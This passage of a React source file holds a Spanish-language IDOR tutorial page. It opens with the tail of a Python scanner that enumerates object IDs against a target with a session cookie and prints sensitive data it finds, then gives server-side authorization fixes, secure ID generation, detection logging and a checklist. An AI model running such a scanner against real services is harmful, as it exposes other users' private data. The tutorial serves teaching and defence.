                    result['sensitive'] = sensitive
                    result['success'] = True
                    
                    # Try to parse JSON if possible
                    try:
                        json_data = response.json()
                        result['has_json'] = True
                    except:
                        result['has_json'] = False
            
            return result
            
        except requests.RequestException as e:
            return {
                'id': id_value,
                'url': url,
                'error': str(e),
                'success': False
            }
    
    def scan(self):
        """Run the scan"""
        print(f"[*] Starting IDOR scan")
        print(f"[*] Target: {self.base_url}")
        print(f"[*] Range: {self.start_id} to {self.end_id}")
        print(f"[*] Threads: {self.threads}")
        print("-" * 60)
        
        results = []
        vulnerable_ids = []
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = {executor.submit(self.test_id, i): i 
                      for i in range(self.start_id, self.end_id + 1)}
            
            completed = 0
            for future in as_completed(futures):
                completed += 1
                result = future.result()
                results.append(result)
                
                if result.get('success'):
                    vulnerable_ids.append(result['id'])
                    print(f"[!] POTENTIAL IDOR FOUND! ID: {result['id']}")
                    print(f"    URL: {result['url']}")
                    print(f"    Status: {result['status']}")
                    print(f"    Length: {result['length']}")
                    for finding in result.get('sensitive', []):
                        print(f"    [{finding['type']}] {finding['value']}")
                    print("-" * 40)
                
                # Progress indicator
                if completed % 100 == 0:
                    print(f"[*] Progress: {completed}/{self.end_id - self.start_id + 1}")
        
        # Summary
        print("=" * 60)
        print("[*] SCAN COMPLETE")
        print(f"[*] Total URLs tested: {len(results)}")
        print(f"[*] Potential IDORs found: {len(vulnerable_ids)}")
        
        if vulnerable_ids:
            print("[*] Vulnerable IDs:")
            for vid in sorted(vulnerable_ids):
                print(f"    - {vid}")
        
        return vulnerable_ids

def main():
    if len(sys.argv) != 6:
        print("Usage: python3 idor_scanner.py <url> <cookie> <start_id> <end_id> <threads>")
        print("Example: python3 idor_scanner.py 'https://example.com/api/users/123/profile' 'session=abc123' 1 1000 10")
        sys.exit(1)
    
    url = sys.argv[1]
    cookie = sys.argv[2]
    start = int(sys.argv[3])
    end = int(sys.argv[4])
    threads = int(sys.argv[5])
    
    scanner = IDORScanner(url, cookie, start, end, threads)
    scanner.scan()

if __name__ == "__main__":
    main()`}
          </code></pre>
        </div>

        <h2>Prevención de IDOR</h2>

        <div className="note-box">
          <strong>🚫 REGLA DE ORO:</strong> Nunca confíes en que el cliente enviará 
          IDs válidos. Siempre verifica permisos en el servidor para cada solicitud,
          independientemente de cómo se autentique el usuario.
        </div>

        <h3>1. Controles de Acceso Basados en el Usuario</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Implementación segura en diferentes lenguajes</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('def get_resource(request, resource_id):\n    if request.user.id != resource_id and not request.user.is_admin:\n        raise PermissionDenied()', 'code13')}
            >
              {copied === 'code13' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# PYTHON (Django) - Verificación explícita
def get_user_profile(request, user_id):
    # Siempre verificar permisos ANTES de acceder a datos
    if request.user.id != int(user_id) and not request.user.is_staff:
        raise PermissionDenied("No permission to access this profile")
    
    # Solo entonces obtener datos
    user = User.objects.get(id=user_id)
    return render(request, 'profile.html', {'user': user})

# PYTHON (Flask)
@app.route('/api/users/<int:user_id>')
@login_required
def get_user(user_id):
    # Verificar que el usuario solo acceda a sus datos
    if current_user.id != user_id and not current_user.is_admin:
        return jsonify({"error": "Forbidden"}), 403
    
    user = User.query.get_or_404(user_id)
    return jsonify(user.to_dict())

# NODE.JS (Express)
app.get('/api/users/:id', authenticate, (req, res) => {
    const requestedId = parseInt(req.params.id);
    
    // Verificar que el usuario solo acceda a sus datos
    if (req.user.id !== requestedId && !req.user.isAdmin) {
        return res.status(403).json({ error: 'Forbidden' });
    }
    
    User.findById(requestedId, (err, user) => {
        if (err) return res.status(404).json({ error: 'User not found' });
        res.json(user);
    });
});

# PHP (Laravel)
public function show($id)
{
    $user = User::find($id);
    
    // Verificar permisos
    if (auth()->id() != $user->id && !auth()->user()->isAdmin()) {
        abort(403, 'Unauthorized access');
    }
    
    return view('profile', compact('user'));
}

# JAVA (Spring)
@GetMapping("/api/users/{id}")
public ResponseEntity<User> getUser(@PathVariable Long id) {
    User currentUser = getCurrentUser();
    User requestedUser = userService.findById(id);
    
    // Verificar permisos
    if (!currentUser.getId().equals(id) && !currentUser.isAdmin()) {
        return ResponseEntity.status(HttpStatus.FORBIDDEN).build();
    }
    
    return ResponseEntity.ok(requestedUser);
}`}
          </code></pre>
        </div>

        <h3>2. UUIDs Aleatorios y No Predictibles</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Generar IDs seguros no enumerables</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('import uuid\n# Siempre usar UUID v4 (aleatorio)\nsecure_id = uuid.uuid4()', 'code14')}
            >
              {copied === 'code14' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# PYTHON - UUID v4 (recomendado)
import uuid

def generate_secure_id():
    """Generate a secure random UUID"""
    return str(uuid.uuid4())
    # Ejemplo: "123e4567-e89b-12d3-a456-426614174000"

# PYTHON - Secrets module (más seguro para tokens)
import secrets

def generate_secure_token():
    """Generate a URL-safe secure token"""
    return secrets.token_urlsafe(32)
    # Ejemplo: "abc123-xyz789-..."

# NODE.JS - Crypto module
const crypto = require('crypto');

function generateSecureId() {
    return crypto.randomBytes(16).toString('hex');
    // Ejemplo: "a1b2c3d4e5f678901234567890123456"
}

# PHP
function generateSecureId() {
    return bin2hex(random_bytes(16));
    // Ejemplo: "5f4dcc3b5aa765d61d8327deb882cf99"
}

# JAVA
import java.util.UUID;

UUID secureId = UUID.randomUUID();

# C#
Guid secureId = Guid.NewGuid();

# CARACTERÍSTICAS DE IDs SEGUROS:
# 1. Suficientemente largos (≥ 16 bytes / 128 bits)
# 2. Verdaderamente aleatorios (no pseudo-aleatorios)
# 3. No secuenciales
# 4. No contienen información del usuario
# 5. Resistentes a guessing/bruteforce

# IMPORTANTE:
# Los IDs seguros solo hacen más difícil la enumeración,
# pero NO reemplazan los controles de acceso.
# ¡SIEMPRE verificar permisos en el servidor!`}
          </code></pre>
        </div>

        <h3>3. Referencias Indirectas y Session-Based</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Patrones de diseño para prevenir IDOR</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('// Usar /me en lugar de IDs explícitos\nGET /api/users/me/profile\nGET /api/users/me/documents', 'code15')}
            >
              {copied === 'code15' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# PATRÓN 1: ENDPOINTS RELATIVOS AL USUARIO
# En lugar de:
GET /api/users/123/profile
GET /api/users/123/documents
GET /api/users/123/orders

# Usar:
GET /api/users/me/profile
GET /api/users/me/documents
GET /api/users/me/orders

# El servidor obtiene el ID de la sesión/token
# Ejemplo en código:
@app.route('/api/users/me/profile')
@login_required
def my_profile():
    # Obtener ID de la sesión actual
    user_id = current_user.id
    user = User.query.get(user_id)
    return jsonify(user.to_dict())

# PATRÓN 2: MAPAS INDIRECTOS EN SERVIDOR
# Cliente envía identificador temporal
POST /api/documents/access
{
    "document_token": "abc123xyz"
}

# Servidor mapea token a documento real
tokens = {
    "abc123xyz": {"user_id": 123, "doc_id": 456, "expires": timestamp}
}

# PATRÓN 3: TOKENS CON CONTEXTO
# Generar token HMAC con user_id + resource_id + salt
import hmac
import hashlib

def generate_access_token(user_id, resource_id):
    secret = app.config['SECRET_KEY']
    message = f"{user_id}:{resource_id}".encode()
    token = hmac.new(secret, message, hashlib.sha256).hexdigest()
    return token

def verify_access_token(token, user_id, resource_id):
    expected = generate_access_token(user_id, resource_id)
    return hmac.compare_digest(token, expected)

# Uso en endpoint:
@app.route('/api/documents/<token>')
@login_required
def get_document(token):
    # El token contiene contexto, no exponer resource_id
    # Verificar token contra base de datos
    doc = Document.query.filter_by(access_token=token).first()
    if not doc:
        return 404
    
    # Verificar que el usuario tiene permiso
    if doc.user_id != current_user.id:
        return 403
    
    return send_file(doc.path)

# PATRÓN 4: HIERARCHICAL ACCESS CONTROL
# Estructura de datos con control de acceso jerárquico
class Document:
    def can_access(self, user):
        return self.owner_id == user.id or user.is_admin

@app.route('/api/documents/<doc_id>')
@login_required
def get_document(doc_id):
    doc = Document.query.get(doc_id)
    if not doc or not doc.can_access(current_user):
        return 404  # No revelar existencia
    return jsonify(doc.to_dict())`}
          </code></pre>
        </div>

        <h3>4. Logging y Monitoreo</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Detectar intentos de IDOR</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# Loggear accesos a recursos sensibles\n# Alertar sobre patrones sospechosos', 'code16')}
            >
              {copied === 'code16' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# LOGGING DE ACCESOS A RECURSOS
import logging
from datetime import datetime

def log_resource_access(user, resource_type, resource_id, action, success):
    """Log all resource access attempts"""
    log_entry = {
        'timestamp': datetime.utcnow().isoformat(),
        'user_id': user.id,
        'username': user.username,
        'resource_type': resource_type,
        'resource_id': resource_id,
        'action': action,
        'success': success,
        'ip': request.remote_addr,
        'user_agent': request.user_agent.string
    }
    logging.info(f"RESOURCE_ACCESS: {log_entry}")
    
    # Detectar patrones sospechosos
    check_suspicious_patterns(user, resource_id, success)

def check_suspicious_patterns(user, resource_id, success):
    """Detect potential IDOR attempts"""
    # Patrón 1: Múltiples accesos fallidos a diferentes IDs
    recent_failures = get_recent_failures(user.id, minutes=5)
    if len(recent_failures) > 10:
        alert_admin(f"Possible IDOR scan from user {user.id}")
    
    # Patrón 2: Acceso exitoso a IDs no relacionados
    previous_access = get_recent_accesses(user.id)
    if previous_access and abs(resource_id - previous_access[-1]) > 100:
        if not user.is_admin:
            alert_admin(f"Unusual resource access pattern: {user.id}")

# ENTRYPOINT DECORATOR
def require_ownership(resource_type):
    def decorator(f):
        @wraps(f)
        def decorated_function(*args, **kwargs):
            resource_id = kwargs.get(f'{resource_type}_id')
            user = current_user
            
            # Obtener recurso
            resource = get_resource(resource_type, resource_id)
            
            # Verificar propiedad
            if not resource or resource.user_id != user.id:
                log_resource_access(user, resource_type, resource_id, 
                                  'access', False)
                return jsonify({"error": "Not found"}), 404
            
            # Log acceso exitoso
            log_resource_access(user, resource_type, resource_id, 
                              'access', True)
            
            return f(*args, **kwargs)
        return decorated_function
    return decorator

# Uso:
@app.route('/api/documents/<int:document_id>')
@login_required
@require_ownership('document')
def get_document(document_id):
    doc = Document.query.get(document_id)
    return jsonify(doc.to_dict())`}
          </code></pre>
        </div>

        <h2>Checklist de Seguridad para IDOR</h2>

        <div className="tip-box">
          <strong>✅ CHECKLIST PARA DESARROLLADORES:</strong>
          <ul>
            <li>☐ Implementar controles de acceso en CADA endpoint (no confiar en frontend)</li>
            <li>☐ Verificar que el usuario autenticado es propietario del recurso solicitado</li>
            <li>☐ Usar UUID v4 en lugar de IDs secuenciales para recursos públicos</li>
            <li>☐ Implementar endpoints relativos (/me) cuando sea posible</li>
            <li>☐ Aplicar rate limiting en endpoints sensibles</li>
            <li>☐ Loggear todos los accesos a recursos y monitorizar patrones sospechosos</li>
            <li>☐ Usar pruebas automáticas (Autorize, scripts) para detectar IDOR</li>
            <li>☐ No exponer IDs internos en URLs si no es necesario</li>
            <li>☐ Validar que el ID pertenece al contexto del usuario (ej: user_id en sesión)</li>
            <li>☐ Usar Object-Level Authorization en APIs (BOLA prevention)</li>
            <li>☐ Responder con 404 (Not Found) en lugar de 403 cuando sea apropiado</li>
            <li>☐ Realizar pentesting regular de controles de acceso</li>
          </ul>
        </div>

        <h2>Laboratorios de Práctica</h2>
        <p>Practica IDOR en entornos seguros:</p>
        <ul>
          <li>
            <a href="https://portswigger.net/web-security/access-control" target="_blank" rel="noopener noreferrer">
              PortSwigger Access Control Labs
            </a> - Los mejores laboratorios de IDOR
          </li>
          <li>
            <a href="https://github.com/OWASP/NodeGoat" target="_blank" rel="noopener noreferrer">
              OWASP NodeGoat
            </a> - Aplicación vulnerable con IDOR
          </li>
          <li>
            <a href="https://www.hackthebox.com/" target="_blank" rel="noopener noreferrer">
              HackTheBox Machines
            </a> - Múltiples máquinas con IDOR
          </li>
          <li>
            <a href="https://tryhackme.com/room/idor" target="_blank" rel="noopener noreferrer">
              TryHackMe IDOR Room
            </a> - Room específico de IDOR
          </li>
          <li>
            <a href="https://github.com/rapid7/hackazon" target="_blank" rel="noopener noreferrer">
              Hackazon
            </a> - Aplicación vulnerable completa
          </li>
        </ul>

        <h2>Recursos Adicionales</h2>
        <ul>
          <li>
            <a href="https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References" target="_blank" rel="noopener noreferrer">
              OWASP Testing Guide - IDOR
            </a>
          </li>
          <li>
            <a href="https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">
              OWASP Authorization Cheat Sheet
            </a>
          </li>
          <li>
            <a href="https://github.com/OWASP/API-Security" target="_blank" rel="noopener noreferrer">
              OWASP API Security Project
            </a>
          </li>
          <li>
            <a href="https://blog.intigriti.com/hackademy/idor/" target="_blank" rel="noopener noreferrer">
              Intigriti Hackademy - IDOR
            </a>
          </li>
          <li>
            <a href="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References" target="_blank" rel="noopener noreferrer">
              PayloadsAllTheThings - IDOR
            </a>
          </li>
          <li>
            <a href="https://cwe.mitre.org/data/definitions/639.html" target="_blank" rel="noopener noreferrer">
              CWE-639: Authorization Bypass Through User-Controlled Key
            </a>
          </li>
        </ul>

        <div className="note-box">
          <strong>📖 GLOSARIO RÁPIDO:</strong>
          <ul>
            <li><strong>IDOR:</strong> Insecure Direct Object Reference</li>
            <li><strong>BOLA:</strong> Broken Object Level Authorization (término en APIs)</li>
            <li><strong>Horizontal Privilege Escalation:</strong> Acceder a recursos de usuarios del mismo nivel</li>
            <li><strong>Vertical Privilege Escalation:</strong> Acceder a recursos de usuarios con más privilegios</li>
            <li><strong>Mass Assignment:</strong> Modificar campos no permitidos en actualizaciones</li>
            <li><strong>UUID:</strong> Universally Unique Identifier</li>
            <li><strong>JWT:</strong> JSON Web Token</li>
          </ul>
        </div>

      </main>

      {/* Navegación */}
      <footer className="tutorial-navigation">
        <a href="/hackademy/crypto-rsa" className="nav-button prev">
          ← Criptografía RSA
        </a>
        <a href="/hackademy/metasploit" className="nav-button next">
          Metasploit Framework →
        </a>
      </footer>
    </div>
  );
};

export default IDOR;